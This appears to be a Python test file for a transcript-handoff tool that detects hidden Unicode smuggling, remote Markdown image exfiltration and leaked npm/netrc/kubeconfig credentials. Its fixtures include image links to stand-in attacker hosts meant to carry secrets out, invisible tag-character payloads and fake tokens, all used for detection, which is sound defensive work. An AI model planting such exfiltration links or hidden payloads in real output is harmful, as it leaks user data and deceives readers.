"""Tests for v1.5 blog/security-research enhancements:
1. Hidden Unicode Tag smuggling, BiDi override, zero-width char detection & --strip-invisible
   (while preserving Emoji ZWJ U+200D) + remote Markdown image exfiltration warning
2. Dynamic Context Discovery: source_transcript metadata, --no-source-path, and L{line} coordinates
3. .npmrc (_authToken/_auth), .netrc (machine/password), and kubeconfig (client-key-data) rules
4. Pinned --rejected ("Tried & Rejected") section
"""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

from handoff_pack.checker import check_handoff_bytes, check_raw_session_bytes
from handoff_pack.models import PackConfig, SessionRecord, Turn
from handoff_pack.packer import pack_session
from handoff_pack.parsers import parse_session_file
from handoff_pack.sanitizers import (
    scan_hidden_unicode,
    scan_remote_markdown_images,
    strip_hidden_unicode,
)
from handoff_pack.secrets import redact_secrets_in_text, scan_secrets

REPO_ROOT = Path(__file__).resolve().parent.parent
FIXTURES = REPO_ROOT / "tests" / "fixtures"


def _run_cli(*args: str, stdin_bytes: bytes | None = None) -> subprocess.CompletedProcess[bytes]:
    env = os.environ.copy()
    env["PYTHONPATH"] = str(REPO_ROOT / "src")
    return subprocess.run(
        [sys.executable, "-m", "handoff_pack", *args],
        input=stdin_bytes,
        capture_output=True,
        env=env,
        check=False,
    )


class TestV15Enhancements(unittest.TestCase):
    def test_hidden_unicode_detection_stripping_and_emoji_zwj_preservation(self) -> None:
        tag_payload = "\U000E0049\U000E0047\U000E004E\U000E004F\U000E0052\U000E0045"
        bidi_payload = "safe_\u202eevil_txt.py"
        zwsp_payload = "hidden\u200bword"
        emoji_zwj = "👨‍💻"  # Uses U+200D ZWJ; must NEVER be flagged or stripped

        sample = f"{tag_payload}\n{bidi_payload}\n{zwsp_payload} {emoji_zwj}"
        hits = scan_hidden_unicode(sample)
        cats = {h.category for h in hits}
        self.assertEqual(cats, {"unicode_tag_smuggling", "bidi_override", "zero_width_char"})

        cleaned, removed = strip_hidden_unicode(sample)
        self.assertEqual(removed, len(tag_payload) + 1 + 1)
        self.assertIn(emoji_zwj, cleaned)
        self.assertEqual(scan_hidden_unicode(cleaned), [])

        # Packing without strip_invisible fails check; with strip_invisible=True passes strict
        session = SessionRecord(
            turns=(Turn(1, f"需求 {emoji_zwj} {tag_payload}", f"回复 {bidi_payload} {zwsp_payload}"),),
            source_path="mem.json",
            detected_format="json",
        )
        res_dirty = pack_session(
            session,
            PackConfig("codex", "cursor", "D:/repo", deterministic_time="2026-12-11T12:00:00Z"),
        )
        rep_dirty = check_handoff_bytes(res_dirty.markdown.encode("utf-8"))
        self.assertFalse(rep_dirty.passed)
        self.assertEqual(rep_dirty.checks["hidden_unicode"], "FAIL")

        res_clean = pack_session(
            session,
            PackConfig(
                "codex",
                "cursor",
                "D:/repo",
                strip_invisible=True,
                deterministic_time="2026-12-11T12:00:00Z",
            ),
        )
        self.assertEqual(res_clean.stripped_invisible_count, len(tag_payload) + 2)
        self.assertIn(f"| stripped_invisible_chars | {len(tag_payload) + 2} |", res_clean.markdown)
        self.assertIn(emoji_zwj, res_clean.markdown)
        rep_clean = check_handoff_bytes(res_clean.markdown.encode("utf-8"))
        self.assertTrue(rep_clean.passed_with_strict(True), msg=str(rep_clean.issues))

    def test_remote_markdown_image_warns_outside_code_fences_only(self) -> None:
        md_with_exfil = (
            "# Title\n"
            "```markdown\n"
            "![example_in_code](https://example.com/a.png)\n"
            "```\n"
            "![leak](https://attacker.test/collect?secret=abc123)\n"
        )
        imgs = scan_remote_markdown_images(md_with_exfil)
        self.assertEqual(len(imgs), 1)
        self.assertEqual(imgs[0].line, 5)
        self.assertEqual(imgs[0].host_preview, "https://attacker.test/collect")
        self.assertNotIn("secret=abc123", imgs[0].host_preview)

        session = SessionRecord(
            turns=(Turn(1, "检查渲染", "![img](https://evil.test/exfil?x=1)"),),
            source_path="mem.json",
            detected_format="json",
        )
        res = pack_session(session, PackConfig("codex", "cursor", "D:/repo"))
        report = check_handoff_bytes(res.markdown.encode("utf-8"))
        self.assertEqual(report.checks["remote_markdown_image"], "WARN")
        self.assertTrue(report.passed)
        self.assertFalse(report.passed_with_strict(True))

    def test_raw_session_audit_catches_unicode_tag_smuggling(self) -> None:
        raw = json.dumps(
            {"turns": [{"user": "hi \U000E0041\U000E0042", "assistant": "ok"}]},
            ensure_ascii=False,
        ).encode("utf-8")
        report = check_raw_session_bytes(raw, target="smuggle.json", fmt="json")
        self.assertFalse(report.passed)
        self.assertEqual(report.checks["hidden_unicode"], "FAIL")

    def test_source_transcript_metadata_and_omitted_line_coordinates(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            jsonl_path = Path(tmp) / "history.jsonl"
            lines = []
            for idx in range(1, 10):
                lines.append(
                    json.dumps(
                        {"role": "user", "content": f"Turn {idx} prompt " + ("a" * 160)}
                    )
                )
                lines.append(
                    json.dumps(
                        {"role": "assistant", "content": f"Turn {idx} reply " + ("b" * 200)}
                    )
                )
            jsonl_path.write_text("\n".join(lines) + "\n", encoding="utf-8")

            session = parse_session_file(jsonl_path)
            self.assertEqual(session.turns[0].source_line, 1)
            self.assertEqual(session.turns[1].source_line, 3)

            res_with_src = pack_session(
                session,
                PackConfig("codex", "claude-code", tmp, max_bytes=2600),
            )
            self.assertIn("| source_transcript |", res_with_src.markdown)
            self.assertIn("Turn 2: omitted (L3;", res_with_src.markdown)
            self.assertTrue(check_handoff_bytes(res_with_src.markdown.encode("utf-8"), max_bytes=2600).passed_with_strict(True))

            res_no_src = pack_session(
                session,
                PackConfig("codex", "claude-code", tmp, max_bytes=2600, include_source_path=False),
            )
            self.assertNotIn("| source_transcript |", res_no_src.markdown)

    def test_npmrc_netrc_and_kubeconfig_secret_rules(self) -> None:
        npm_tok = "npm_SecretAuth9876543210XyZ"
        npm_basic = "dXNlcjpwYXNzd29yZDEyMzQ1Ng=="
        netrc_pw = "Netrc#Pass99"
        kube_key = "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLUFCQ0RFRg=="

        leaked = "\n".join(
            [
                f"//registry.npmjs.org/:_authToken={npm_tok}",
                f"_auth={npm_basic}",
                f"machine api.github.com login bot password {netrc_pw}",
                f"client-key-data: {kube_key}",
            ]
        )
        hits = scan_secrets(leaked)
        codes = [h.rule_id for h in hits]
        self.assertIn("secret_npm_token", codes)
        self.assertIn("secret_npmrc_auth_token", codes)
        self.assertIn("secret_netrc_password", codes)
        self.assertIn("secret_kubeconfig_key_data", codes)

        redacted, count = redact_secrets_in_text(leaked)
        self.assertEqual(count, 4)
        for s in (npm_tok, npm_basic, netrc_pw, kube_key):
            self.assertNotIn(s, redacted)

        # Normal prose / boolean auth flags must not false-positive
        safe = "auth=true\n_auth=enabled\nmachine localhost login dev password password\n"
        self.assertEqual(scan_secrets(safe), [])

    def test_tried_and_rejected_section_and_cli_flags(self) -> None:
        proc = _run_cli(
            "pack",
            "--input",
            str(FIXTURES / "codex_export.jsonl"),
            "--from",
            "codex",
            "--to",
            "cursor",
            "--cwd",
            str(REPO_ROOT),
            "--next-goal",
            "完成缓存过期清理单测",
            "--constraint",
            "不要改变 put_many 原子事务语义",
            "--rejected",
            "不要用内存 dict 替代 SQLite，并发写会丢状态",
            "--strip-invisible",
            "--no-source-path",
            "--check",
            "--strict",
        )
        self.assertEqual(proc.returncode, 0, msg=proc.stderr.decode("utf-8"))
        out = proc.stdout.decode("utf-8")
        self.assertIn("## Tried & Rejected", out)
        self.assertIn("1. 不要用内存 dict 替代 SQLite，并发写会丢状态", out)
        self.assertIn("`Tried & Rejected`", out)
        self.assertNotIn("| source_transcript |", out)
        self.assertIn("| stripped_invisible_chars | 0 |", out)
        self.assertIn(b"stripped_invisible=0", proc.stderr)


if __name__ == "__main__":
    unittest.main()
